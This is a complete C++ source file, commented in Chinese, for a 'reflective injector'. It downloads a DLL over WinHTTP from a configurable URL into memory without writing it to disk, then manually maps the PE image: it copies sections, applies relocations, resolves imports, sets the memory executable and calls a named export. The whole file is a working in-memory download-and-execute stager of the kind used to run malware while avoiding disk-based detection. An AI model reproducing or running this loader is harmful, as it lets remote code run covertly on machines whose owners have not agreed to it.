/**
 * @file injector.cpp
 * @brief 反射注入器 - 从HTTP服务器下载DLL并进行反射注入
 * 
 * 本程序实现了一个反射注入器，核心功能：
 * 1. 通过HTTP从远程服务器下载DLL文件到内存
 * 2. 手动解析PE结构（不依赖操作系统加载器）
 * 3. 将DLL加载到进程内存并修复重定位和导入表
 * 4. 调用DLL的导出函数
 * 
 * 编译命令: g++ -o injector.exe injector.cpp config.cpp -lws2_32 -lwinhttp
 */

#include <winsock2.h>    // Windows Sockets 2
#include <windows.h>     // Windows API
#include <winhttp.h>    // WinHTTP客户端
#include <iostream>     // 标准输入输出
#include <string>       // 字符串类
#include <vector>       // 动态数组

#include "config.h"     // 配置管理

#pragma comment(lib, "ws2_32.lib")   // 链接WS2_32库
#pragma comment(lib, "winhttp.lib")  // 链接WinHTTP库

/**
 * @brief 导出函数类型定义
 * 
 * 无参数无返回值的函数指针类型。
 * 用于存储从DLL导出的函数地址。
 */
typedef void (*ExportedFunc)();

/**
 * @brief 全局调试标志
 * 
 * 决定是否输出详细的调试信息。
 */
bool g_debug = false;

/**
 * @brief 从HTTP服务器下载DLL到内存
 * 
 * 使用WinHTTP API从指定URL下载DLL文件内容，
 * 直接存储到内存缓冲区中，不写入磁盘。
 * 
 * @param url DLL文件的HTTP URL
 * @param buffer 用于存储下载内容的vector引用
 * @return bool 下载成功返回true，失败返回false
 */
bool download_dll_to_memory(const char* url, std::vector<char>& buffer) {
    // URL组件结构，用于解析URL各部分
    URL_COMPONENTS url_comp = {};
    url_comp.dwStructSize = sizeof(url_comp);  // 结构体大小
    
    // 为各组件分配缓冲区并设置最大长度
    wchar_t host[256] = {};
    url_comp.lpszHostName = host;
    url_comp.dwHostNameLength = 256;
    
    wchar_t path[1024] = {};
    url_comp.lpszUrlPath = path;
    url_comp.dwUrlPathLength = 1024;
    
    wchar_t scheme[32] = {};
    url_comp.lpszScheme = scheme;
    url_comp.dwSchemeLength = 32;
    
    // 将ANSI字符串转换为宽字符
    wchar_t url_w[2048];
    MultiByteToWideChar(CP_ACP, 0, url, -1, url_w, 2048);
    
    // 解析URL，提取主机名、路径、端口等信息
    if (!WinHttpCrackUrl(url_w, 0, 0, &url_comp)) {
        std::cerr << "WinHttpCrackUrl failed" << std::endl;
        return false;
    }
    
    // 创建WinHTTP会话
    HINTERNET session = WinHttpOpen(L"ReflectiveLoader", 
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,  // 使用系统代理设置
        NULL,  // 代理设置
        NULL,  // 不使用代理列表
        0);   // 异步选项
    if (!session) {
        std::cerr << "WinHttpOpen failed" << std::endl;
        return false;
    }
    
    // 连接到HTTP服务器
    HINTERNET connect = WinHttpConnect(session, host, url_comp.nPort, 0);
    if (!connect) {
        std::cerr << "WinHttpConnect failed" << std::endl;
        WinHttpCloseHandle(session);
        return false;
    }
    
    // 创建HTTP请求
    HINTERNET request = WinHttpOpenRequest(connect, 
        L"GET",           // HTTP方法
        path,             // 请求路径
        NULL,             // 版本（使用默认HTTP/1.1）
        WINHTTP_NO_REFERER,  // 不发送Referer头
        WINHTTP_DEFAULT_ACCEPT_TYPES,  // 接受任何类型
        0);              // 标志
    if (!request) {
        std::cerr << "WinHttpOpenRequest failed" << std::endl;
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return false;
    }
    
    // 发送HTTP请求
    if (!WinHttpSendRequest(request, 
        WINHTTP_NO_ADDITIONAL_HEADERS,  // 无额外头
        0,  // 额外头长度
        WINHTTP_NO_REQUEST_DATA,  // 无请求数据
        0,  // 请求数据长度
        0,  // 总数据长度
        0)) {  // 上下文
        std::cerr << "WinHttpSendRequest failed" << std::endl;
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return false;
    }
    
    // 接收HTTP响应
    if (!WinHttpReceiveResponse(request, NULL)) {
        std::cerr << "WinHttpReceiveResponse failed" << std::endl;
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return false;
    }
    
    // 查询HTTP状态码
    DWORD status_code = 0;
    DWORD status_code_size = sizeof(status_code);
    WinHttpQueryHeaders(request, 
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,  // 查询状态码并转为数字
        WINHTTP_HEADER_NAME_BY_INDEX, 
        &status_code, 
        &status_code_size, 
        WINHTTP_NO_HEADER_INDEX);
    
    // 检查是否为200 OK
    if (status_code != 200) {
        std::cerr << "HTTP status: " << status_code << std::endl;
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return false;
    }
    
    // 查询响应内容长度
    DWORD content_length = 0;
    DWORD content_length_size = sizeof(content_length);
    WinHttpQueryHeaders(request, 
        WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, 
        &content_length, 
        &content_length_size, 
        WINHTTP_NO_HEADER_INDEX);
    
    // 清空缓冲区，如果知道大小则预分配
    buffer.clear();
    if (content_length > 0) {
        buffer.reserve(content_length);
    }
    
    // 分块读取响应内容
    DWORD bytes_available = 0;
    do {
        bytes_available = 0;
        // 查询可读取的字节数
        if (!WinHttpQueryDataAvailable(request, &bytes_available)) {
            break;
        }
        
        if (bytes_available == 0) break;  // 数据读取完成
        
        // 分配临时缓冲区读取数据块
        std::vector<char> chunk(bytes_available);
        DWORD bytes_read = 0;
        if (!WinHttpReadData(request, chunk.data(), bytes_available, &bytes_read)) {
            break;
        }
        
        // 将读取的数据追加到主缓冲区
        buffer.insert(buffer.end(), chunk.begin(), chunk.begin() + bytes_read);
    } while (bytes_available > 0);
    
    // 关闭所有WinHTTP句柄
    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);
    
    return true;
}

/**
 * @brief 获取PE文件的NT Headers
 * 
 * 从DOS Header开始，定位到PE Header。
 * 
 * @param image_base 内存中PE文件的基地址
 * @return PIMAGE_NT_HEADERS NT Headers指针，失败返回NULL
 */
PIMAGE_NT_HEADERS get_nt_headers(PVOID image_base) {
    // 1. 获取DOS Header
    PIMAGE_DOS_HEADER dos_header = (PIMAGE_DOS_HEADER)image_base;
    // 验证DOS签名 (MZ)
    if (dos_header->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    
    // 2. 通过e_lfanew找到PE Header位置
    PIMAGE_NT_HEADERS nt_headers = (PIMAGE_NT_HEADERS)((BYTE*)image_base + dos_header->e_lfanew);
    // 3. 验证PE签名 ("PE\0\0")
    if (nt_headers->Signature != IMAGE_NT_SIGNATURE) return NULL;
    
    return nt_headers;
}

/**
 * @brief 获取PE数据目录中的指定项
 * 
 * 数据目录包含导入表、导出表、重定位表等信息。
 * 
 * @param image_base PE文件基地址
 * @param entry 数据目录索引 (IMAGE_DIRECTORY_ENTRY_*)
 * @return PVOID 数据目录项的虚拟地址，失败返回NULL
 */
PVOID get_directory_entry(PVOID image_base, DWORD entry) {
    // 获取NT Headers
    PIMAGE_NT_HEADERS nt_headers = get_nt_headers(image_base);
    if (!nt_headers) return NULL;
    
    // 获取指定索引的数据目录
    PIMAGE_DATA_DIRECTORY directory = &nt_headers->OptionalHeader.DataDirectory[entry];
    // 如果虚拟地址为0，表示该项不存在
    if (directory->VirtualAddress == 0) return NULL;
    
    // 转换为实际内存地址
    return (BYTE*)image_base + directory->VirtualAddress;
}

/**
 * @brief 执行重定位修复
 * 
 * 当DLL实际加载地址与预期ImageBase不同时，
 * 需要修复所有写死的地址。
 * 
 * @param module_base DLL加载到的实际地址
 * @param delta 实际地址与预期地址的差值 (actual - expected)
 * @return bool 成功返回true
 */
bool perform_relocation(PVOID module_base, size_t delta) {
    // 获取重定位表
    PIMAGE_BASE_RELOCATION relocation = (PIMAGE_BASE_RELOCATION)get_directory_entry(
        module_base, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    // 如果没有重定位表或为空，直接返回成功
    if (!relocation || relocation->VirtualAddress == 0) return true;

    // 遍历所有重定位块
    while (relocation->VirtualAddress != 0) {
        // 计算本块中有多少个重定位项
        DWORD count = (relocation->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        // 获取重定位数据数组（紧跟在IMAGE_BASE_RELOCATION后面）
        WORD* reloc_data = (WORD*)((BYTE*)relocation + sizeof(IMAGE_BASE_RELOCATION));
        
        // 处理每个重定位项
        for (DWORD i = 0; i < count; i++) {
            // 提取类型（高4位）和偏移（低12位）
            WORD type = reloc_data[i] >> 12;
            WORD offset = reloc_data[i] & 0x0FFF;
            
            // 根据类型处理重定位
            if (type == IMAGE_REL_BASED_HIGHLOW) {        // 32位系统
                // 获取需要重定位的地址
                DWORD* address = (DWORD*)((BYTE*)module_base + relocation->VirtualAddress + offset);
                // 加上delta修正地址
                *address = (DWORD)(*address + delta);
            } else if (type == IMAGE_REL_BASED_DIR64) {   // 64位系统
                ULONGLONG* address = (ULONGLONG*)((BYTE*)module_base + relocation->VirtualAddress + offset);
                *address = (ULONGLONG)(*address + delta);
            }
        }
        
        // 移动到下一个重定位块
        relocation = (PIMAGE_BASE_RELOCATION)((BYTE*)relocation + relocation->SizeOfBlock);
    }
    return true;
}

/**
 * @brief 修复导入表
 * 
 * 加载DLL依赖的其他DLL，并填充IAT（导入地址表），
 * 使DLL可以正确调用外部函数。
 * 
 * @param module_base DLL模块基地址
 * @return bool 成功返回true，失败返回false
 */
bool fix_imports(PVOID module_base) {
    // 获取导入表
    PIMAGE_IMPORT_DESCRIPTOR import_desc = (PIMAGE_IMPORT_DESCRIPTOR)get_directory_entry(
        module_base, IMAGE_DIRECTORY_ENTRY_IMPORT);
    // 没有导入表直接返回成功
    if (!import_desc) return true;

    // 遍历导入描述符数组（每个DLL一个）
    while (import_desc->Name != 0) {
        // 获取DLL名称字符串
        char* dll_name = (char*)((BYTE*)module_base + import_desc->Name);
        // 使用LoadLibrary加载DLL到当前进程
        HMODULE dll = LoadLibraryA(dll_name);
        if (!dll) {
            std::cerr << "Failed to load: " << dll_name << std::endl;
            return false;
        }

        // OriginalFirstThunk: 指向导入名称表（INT），用于查找
        // FirstThunk: 指向导入地址表（IAT），需要填充实际地址
        PIMAGE_THUNK_DATA original = (PIMAGE_THUNK_DATA)((BYTE*)module_base + import_desc->OriginalFirstThunk);
        PIMAGE_THUNK_DATA thunk = (PIMAGE_THUNK_DATA)((BYTE*)module_base + import_desc->FirstThunk);

        // 遍历所有导入函数
        for (; original->u1.AddressOfData != 0; original++, thunk++) {
            // 判断是按序号导入还是按名称导入
            if (original->u1.Ordinal & IMAGE_ORDINAL_FLAG) {
                // 按序号导入：低16位为序号
                thunk->u1.Function = (ULONGLONG)GetProcAddress(dll, (LPCSTR)(original->u1.Ordinal & 0xFFFF));
            } else {
                // 按名称导入：指向IMAGE_IMPORT_BY_NAME
                IMAGE_IMPORT_BY_NAME* import_by_name = (IMAGE_IMPORT_BY_NAME*)((BYTE*)module_base + original->u1.AddressOfData);
                thunk->u1.Function = (ULONGLONG)GetProcAddress(dll, (LPCSTR)import_by_name->Name);
            }
        }
        // 移动到下一个DLL的导入描述符
        import_desc++;
    }
    return true;
}

/**
 * @brief 反射加载DLL到内存
 * 
 * 核心函数：手动完成操作系统加载器的所有工作
 * 1. 解析PE头
 * 2. 分配内存
 * 3. 复制节数据
 * 4. 重定位修复
 * 5. 导入表修复
 * 6. 设置内存保护属性
 * 
 * @param dll_data DLL文件内容（原始PE数据）
 * @param dll_size DLL文件大小
 * @param preferred_base 期望的加载地址（0表示使用DLL默认地址）
 * @param debug 是否输出调试信息
 * @return PVOID 加载后的模块地址，失败返回NULL
 */
PVOID reflective_load(char* dll_data, size_t dll_size, unsigned long long preferred_base, bool debug) {
    // 1. 解析PE头，获取关键信息
    PIMAGE_NT_HEADERS nt_headers = get_nt_headers(dll_data);
    if (!nt_headers) {
        std::cerr << "Invalid PE header" << std::endl;
        return NULL;
    }

    // 如果没有指定期望地址，使用DLL的默认ImageBase
    if (preferred_base == 0) {
        preferred_base = nt_headers->OptionalHeader.ImageBase;
    }

    if (debug) {
        std::cout << "Image Base: 0x" << std::hex << nt_headers->OptionalHeader.ImageBase << std::dec << std::endl;
        std::cout << "Preferred Base: 0x" << std::hex << preferred_base << std::dec << std::endl;
        std::cout << "SizeOfImage: " << nt_headers->OptionalHeader.SizeOfImage << std::endl;
        std::cout << "EntryPoint: 0x" << std::hex << nt_headers->OptionalHeader.AddressOfEntryPoint << std::dec << std::endl;
    }

    // 2. 获取DLL镜像大小
    size_t image_size = nt_headers->OptionalHeader.SizeOfImage;
    
    // 3. 尝试在期望地址分配内存
    // MEM_RESERVE: 保留虚拟内存（不提交物理存储）
    // MEM_TOP_DOWN: 从高地址向低地址分配
    LPVOID allocated_mem = VirtualAlloc((LPVOID)preferred_base, image_size, MEM_RESERVE | MEM_TOP_DOWN, PAGE_READWRITE);
    // 如果期望地址被占用，使用系统分配的地址
    if (!allocated_mem) {
        allocated_mem = VirtualAlloc(NULL, image_size, MEM_RESERVE, PAGE_READWRITE);
    }
    
    // 检查分配是否成功
    if (!allocated_mem) {
        std::cerr << "VirtualAlloc failed: " << GetLastError() << std::endl;
        return NULL;
    }
    
    // 提交物理内存（使内存可读写）
    if (!VirtualAlloc(allocated_mem, image_size, MEM_COMMIT, PAGE_READWRITE)) {
        std::cerr << "VirtualAlloc commit failed: " << GetLastError() << std::endl;
        VirtualFree(allocated_mem, 0, MEM_RELEASE);
        return NULL;
    }

    if (debug) {
        std::cout << "Allocated at: 0x" << std::hex << allocated_mem << std::dec << std::endl;
    }

    // 4. 初始化内存为零
    memset(allocated_mem, 0, image_size);
    
    // 5. 复制PE头到新位置
    DWORD size_of_headers = nt_headers->OptionalHeader.SizeOfHeaders;
    memcpy(allocated_mem, dll_data, size_of_headers);

    // 6. 复制各节数据到对应虚拟地址
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt_headers);
    for (WORD i = 0; i < nt_headers->FileHeader.NumberOfSections; i++) {
        // 只处理有实际数据的节
        if (section->SizeOfRawData > 0 && section->VirtualAddress > 0) {
            // 从文件复制到内存的对应位置
            memcpy((BYTE*)allocated_mem + section->VirtualAddress,
                   dll_data + section->PointerToRawData,
                   section->SizeOfRawData);
        }
        section++;
    }

    // 7. 计算地址差值（如果实际地址与预期不同，需要重定位）
    size_t delta = (size_t)allocated_mem - nt_headers->OptionalHeader.ImageBase;
    if (debug) {
        std::cout << "Delta: 0x" << std::hex << delta << std::dec << std::endl;
    }
    
    // 8. 执行重定位（如果delta不为0）
    if (delta != 0) {
        perform_relocation(allocated_mem, delta);
    }

    // 9. 修复导入表（加载依赖DLL并填充IAT）
    if (!fix_imports(allocated_mem)) {
        std::cerr << "Fix imports failed" << std::endl;
        VirtualFree(allocated_mem, 0, MEM_RELEASE);
        return NULL;
    }

    if (debug) std::cout << "Imports fixed" << std::endl;

    // 10. 获取新的NT Headers（因为内存地址可能变了）
    PIMAGE_NT_HEADERS new_nt_headers = get_nt_headers(allocated_mem);
    
    // 11. 修改内存保护属性为可执行
    DWORD old_protect;
    if (!VirtualProtect(allocated_mem, new_nt_headers->OptionalHeader.SizeOfImage, PAGE_EXECUTE_READ, &old_protect)) {
        std::cerr << "VirtualProtect failed: " << GetLastError() << std::endl;
    }

    // 12. 调用DLL的入口点（DLLMain）
    // 注意：本示例默认不调用DllMain，因为可能引起问题
    if (debug) std::cout << "Skipping DllMain call..." << std::endl;

    // 返回加载后的模块地址
    return allocated_mem;
}

/**
 * @brief 执行反射注入
 * 
 * 完整流程：下载DLL -> 反射加载 -> 调用导出函数
 * 
 * @param url DLL下载URL
 * @param preferred_base 期望的加载地址
 * @param debug 是否启用调试输出
 * @param export_name 要调用的导出函数名
 * @return bool 成功返回true
 */
bool reflect_inject_dll(const char* url, unsigned long long preferred_base, bool debug, const char* export_name) {
    // DLL数据缓冲区
    std::vector<char> dll_buffer;
    
    // 步骤1：下载DLL到内存
    if (debug) std::cout << "Downloading DLL from " << url << "..." << std::endl;
    
    if (!download_dll_to_memory(url, dll_buffer)) {
        std::cerr << "Failed to download DLL" << std::endl;
        return false;
    }

    if (debug) std::cout << "DLL downloaded: " << dll_buffer.size() << " bytes" << std::endl;
    if (debug) std::cout << "Performing reflective injection..." << std::endl;

    // 步骤2：反射加载DLL
    PVOID loaded_base = reflective_load(dll_buffer.data(), dll_buffer.size(), preferred_base, debug);
    if (!loaded_base) {
        std::cerr << "Reflective injection failed" << std::endl;
        return false;
    }

    if (debug) std::cout << "DLL loaded at: 0x" << std::hex << loaded_base << std::dec << std::endl;

    // 步骤3：从导出表查找并调用函数
    // 获取导出表
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)loaded_base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)loaded_base + dos->e_lfanew);
    DWORD expRVA = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY export_dir = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)loaded_base + expRVA);
    
    // 获取导出表数组
    DWORD* names = (DWORD*)((BYTE*)loaded_base + export_dir->AddressOfNames);
    DWORD* functions = (DWORD*)((BYTE*)loaded_base + export_dir->AddressOfFunctions);
    WORD* ordinals = (WORD*)((BYTE*)loaded_base + export_dir->AddressOfNameOrdinals);
    
    // 调试模式输出所有导出函数
    if (debug) {
        std::cout << "Export directory RVA: 0x" << std::hex << expRVA << std::dec << std::endl;
        std::cout << "NumberOfNames: " << export_dir->NumberOfNames << std::endl;
        std::cout << "Available exports:" << std::endl;
        for (DWORD i = 0; i < export_dir->NumberOfNames; i++) {
            const char* name = (const char*)((BYTE*)loaded_base + names[i]);
            DWORD ord = ordinals[i];
            DWORD funcAddr = functions[ord];
            std::cout << "  - " << name << " (ord: " << ord << ", addr: 0x" << std::hex << funcAddr << ")" << std::dec << std::endl;
        }
    }
    
    // 查找指定的导出函数
    ExportedFunc func = NULL;
    for (DWORD i = 0; i < export_dir->NumberOfNames; i++) {
        const char* name = (const char*)((BYTE*)loaded_base + names[i]);
        if (strcmp(name, export_name) == 0) {
            DWORD ord = ordinals[i];
            // 计算函数实际地址 = 模块基地址 + 函数RVA
            func = (ExportedFunc)((BYTE*)loaded_base + functions[ord]);
            if (debug) std::cout << "Found function at: 0x" << std::hex << functions[ord] << std::dec << std::endl;
            break;
        }
    }
    
    // 找到函数则调用
    if (func) {
        if (debug) std::cout << "Calling " << export_name << "..." << std::endl;
        func();  // 调用DLL中的函数
        if (debug) std::cout << "Function called successfully!" << std::endl;
    } else {
        std::cerr << export_name << " not found" << std::endl;
    }

    return true;
}

/**
 * @brief 主函数 - 程序入口
 * 
 * 解析命令行参数，加载配置，执行反射注入。
 */
int main(int argc, char* argv[]) {
    // 1. 加载配置文件（使用默认值）
    Config config;
    LoadConfig("config.ini", config);
    
    // 2. 从配置获取默认值
    std::string url = config.injector.DLLUrl;
    std::string export_name = config.injector.ExportFunction;
    bool debug = config.injector.DebugOutput;

    // 3. 解析命令行参数（可以覆盖配置文件）
    if (argc > 1) {
        for (int i = 1; i < argc; i++) {
            if (strcmp(argv[i], "--url") == 0 && i + 1 < argc) {
                url = argv[++i];  // 覆盖DLL URL
            } else if (strcmp(argv[i], "--debug") == 0) {
                debug = true;  // 启用调试
            } else if (strcmp(argv[i], "--export") == 0 && i + 1 < argc) {
                export_name = argv[++i];  // 覆盖导出函数名
            } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
                std::cout << "Usage: injector.exe [options]" << std::endl;
                std::cout << std::endl;
                std::cout << "Options:" << std::endl;
                std::cout << "  --url <url>      Override DLL download URL (from config)" << std::endl;
                std::cout << "  --export <name> Override export function (from config)" << std::endl;
                std::cout << "  --debug          Enable debug output" << std::endl;
                std::cout << "  --help, -h       Show this help" << std::endl;
                return 0;
            }
        }
    }

    // 检查是否配置了导出函数名
    if (export_name.empty()) {
        std::cerr << "Error: ExportFunction not configured in config.ini" << std::endl;
        return 1;
    }

    // 设置全局调试标志
    g_debug = debug;
    
    // 调试模式输出配置信息
    if (debug) {
        std::cout << "=== Reflective Injection ===" << std::endl;
        std::cout << "URL: " << url << std::endl;
        std::cout << "Export: " << export_name << std::endl;
        std::cout << "===========================" << std::endl;
    }

    // 4. 执行反射注入
    if (reflect_inject_dll(url.c_str(), 0, debug, export_name.c_str())) {
        if (debug) std::cout << "DLL injected and executed successfully!" << std::endl;
    } else {
        std::cerr << "DLL injection failed" << std::endl;
        return 1;
    }

    return 0;
}
